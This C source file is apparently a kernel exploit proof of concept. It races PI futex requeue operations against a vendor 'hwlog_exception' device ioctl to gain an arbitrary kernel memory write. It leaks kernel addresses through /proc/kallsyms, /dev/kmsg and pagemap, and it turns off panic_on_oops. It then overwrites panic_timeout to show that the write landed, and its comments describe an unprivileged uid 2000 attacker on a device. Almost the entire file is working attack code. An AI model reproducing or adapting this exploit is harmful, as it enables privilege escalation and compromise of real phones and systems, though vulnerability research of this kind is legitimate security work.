/* Prove the write primitive LANDS, by writing a value that survives the
 * writer's death and can be read back by a different process.
 *
 * The writer always dies: the walk's final `brk #0x800` kills the task.  So the
 * proof has to come from outside:
 *   - parent forks a child
 *   - child performs the arbitrary write, aiming at panic_timeout
 *   - child dies (BUG)
 *   - PARENT reads /proc/sys/kernel/panic and shows the new value
 *
 * panic_timeout is ideal: writing it cannot break anything (it only delays
 * reboot after a panic), and /proc/sys/kernel/panic exposes it verbatim.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define PAGE             4096ul

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[1024], type, sym[512];
    unsigned long long addr, found = 0;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%llx %c %511s", &addr, &type, sym) != 3) continue;
        if (!strcmp(sym, name)) { found = addr; break; }
    }
    fclose(f);
    return found;
}

static uint64_t linear_base(void)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[4096];
    uint64_t base = 0;
    static const char tag[] = "memory  : 0x";
    int eg = 0;
    for (int i = 0; i < 400000 && eg < 4000; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { eg++; usleep(200); continue; } break; }
        eg = 0;
        b[n] = 0;
        char *p = strstr(b, tag);
        if (p) { base = strtoull(p + sizeof(tag) - 1, NULL, 16); break; }
    }
    close(fd);
    return base;
}

static uint64_t pfn_of(void *p)
{
    int fd = open("/proc/self/pagemap", O_RDONLY);
    if (fd < 0) return 0;
    uint64_t e = 0;
    off_t off = ((uintptr_t)p / PAGE) * sizeof(e);
    if (pread(fd, &e, sizeof e, off) != (ssize_t)sizeof e) { close(fd); return 0; }
    close(fd);
    if (!(e >> 63)) return 0;
    return e & ((1ull << 55) - 1);
}

static void read_panic(const char *tag)
{
    char b[64] = {0};
    int fd = open("/proc/sys/kernel/panic", O_RDONLY);
    if (fd >= 0) { read(fd, b, sizeof b - 1); close(fd); }
    printf("[wp] %s panic_timeout = %s", tag, b[0] ? b : "(unreadable)\n");
    fflush(stdout);
}

/* Child: perform a write that satisfies the brk assertion, so it completes
 * WITHOUT faulting.  Target is inside our own aliased page, which lets us set
 * *(target+0x20) = A and keep the walk alive. */
static void do_write_self(unsigned long long task)
{
    uint64_t lb = linear_base();
    unsigned char *u = mmap(NULL, PAGE, PROT_READ|PROT_WRITE,
                            MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if (!lb || u == MAP_FAILED) _exit(3);
    for (size_t i = 0; i < PAGE; i += 64) u[i] = (unsigned char)i;
    uint64_t pfn = pfn_of(u);
    if (!pfn) _exit(4);
    uint64_t alias = lb + ((pfn << 12) - 0x40000000ull);

    uint64_t target   = alias + 0x200;   /* where the store lands      */
    uint64_t x27      = target - 0x18;   /* *(A+0x10)                  */
    *(uint64_t *)(u + 0x10) = x27;
    *(uint64_t *)(u + 0x18) = task;
    *(uint64_t *)(u + 0x200 + 0x20) = alias;  /* makes *(x27+0x38) == A */
    *(uint64_t *)(u + 0x200) = 0;             /* clear the destination  */

    printf("[ws] alias=%#llx target=%#llx (page+0x200) task=%#llx\n",
           (unsigned long long)alias, (unsigned long long)target, task);
    printf("[ws] pre-write  *(target)=%#llx  *(target+0x20)=%#llx\n",
           *(uint64_t *)(u + 0x200), *(uint64_t *)(u + 0x220));
    fflush(stdout);

    memset(g_buf, 0, sizeof g_buf);
    *(uint64_t *)(g_buf + WAITER_OFF + 0x38) = alias;
    *(uint32_t *)(g_buf + WAITER_OFF + 0x40) = 139;

    void *pg = mmap(NULL, PAGE, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) _exit(5);
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) _exit(6);

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);

    /* Report the result through a file as well: stdout can be lost if the
     * process is torn down quickly. */
    uint64_t got = *(uint64_t *)(u + 0x200);
    printf("[ws] WALK RETURNED, post-write *(target)=%#llx (expect alias %#llx) %s\n",
           (unsigned long long)got, (unsigned long long)alias,
           got == alias ? "MATCH" : "MISMATCH");
    fflush(stdout);
    int rf = open("/tmp/ws_result", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (rf >= 0) {
        char msg[160];
        int n = snprintf(msg, sizeof msg, "target=%#llx got=%#llx alias=%#llx %s\n",
                         (unsigned long long)target, (unsigned long long)got,
                         (unsigned long long)alias, got == alias ? "MATCH" : "MISMATCH");
        write(rf, msg, (size_t)n);
        close(rf);
    }
    sleep(1);
    _exit(got == alias ? 0 : 1);
}

/* Child: perform the write aimed at `wtarget`. Never returns. */
static void do_write(unsigned long long wtarget, unsigned long long task)
{
    uint64_t lb = linear_base();
    unsigned char *u = mmap(NULL, PAGE, PROT_READ|PROT_WRITE,
                            MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if (!lb || u == MAP_FAILED) _exit(3);
    for (size_t i = 0; i < PAGE; i += 64) u[i] = (unsigned char)i;
    uint64_t pfn = pfn_of(u);
    if (!pfn) _exit(4);
    uint64_t alias = lb + ((pfn << 12) - 0x40000000ull);

    *(uint64_t *)(u + 0x10) = wtarget - 0x18;   /* store lands on wtarget */
    *(uint64_t *)(u + 0x18) = task;             /* plausible task pointer */

    memset(g_buf, 0, sizeof g_buf);
    *(uint64_t *)(g_buf + WAITER_OFF + 0x38) = alias;
    *(uint32_t *)(g_buf + WAITER_OFF + 0x40) = 139;

    void *pg = mmap(NULL, PAGE, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) _exit(5);
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) _exit(6);

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    for (;;) pause();
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);

    /* Mirror the real threat model: on the device the attacker is uid 2000, not
     * root.  Dropping here shows which primitives survive that -- notably
     * /proc/self/pagemap and /dev/kmsg, which are root-only by default. */
    if (getenv("DROP") || (argc > 1 && !strcmp(argv[1], "drop"))) {
        if (setgid(2000) || setuid(2000))
            printf("[wp] setuid(2000) FAILED\n");
        else
            printf("[wp] dropped to uid=%d\n", getuid());
    }

    if (argc > 1) {
        char *a = argv[1];
        size_t L = strlen(a);
        while (L && (a[L-1] == '\n' || a[L-1] == ' ' || a[L-1] == '='))
            a[--L] = 0;
        printf("[wp] mode=[%s]\n", a);
        fflush(stdout);
    }

    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }

    unsigned long long task = ksym("init_task");
    unsigned long long wtarget = ksym("panic_timeout");
    printf("[wp] init_task=%#llx panic_timeout=%#llx\n", task, wtarget);
    if (!task || !wtarget) { printf("[wp] symbol lookup failed\n"); return 1; }

    read_panic("before:");

    pid_t c = fork();
    if (c == 0) {
        if (argc > 1 && !strcmp(argv[1], "self")) do_write_self(task);
        do_write(wtarget, task);
        _exit(0);
    }
    printf("[wp] child pid=%d doing the write\n", c);
    fflush(stdout);

    /* The child will die from the walk's BUG; wait a bounded time. */
    for (int i = 0; i < 100; i++) {
        int st = 0;
        if (waitpid(c, &st, WNOHANG) == c) break;
        usleep(100000);
    }
    kill(c, SIGKILL);
    int st = 0;
    waitpid(c, &st, 0);
    usleep(200000);

    read_panic("after: ");
    {
        char buf[256] = {0};
        int rf = open("/tmp/ws_result", O_RDONLY);
        if (rf >= 0) { read(rf, buf, sizeof buf - 1); close(rf); }
        printf("[wp] child result file: %s", buf[0] ? buf : "(absent)\n");
    }
    printf("[wp] done\n");
    return 0;
}
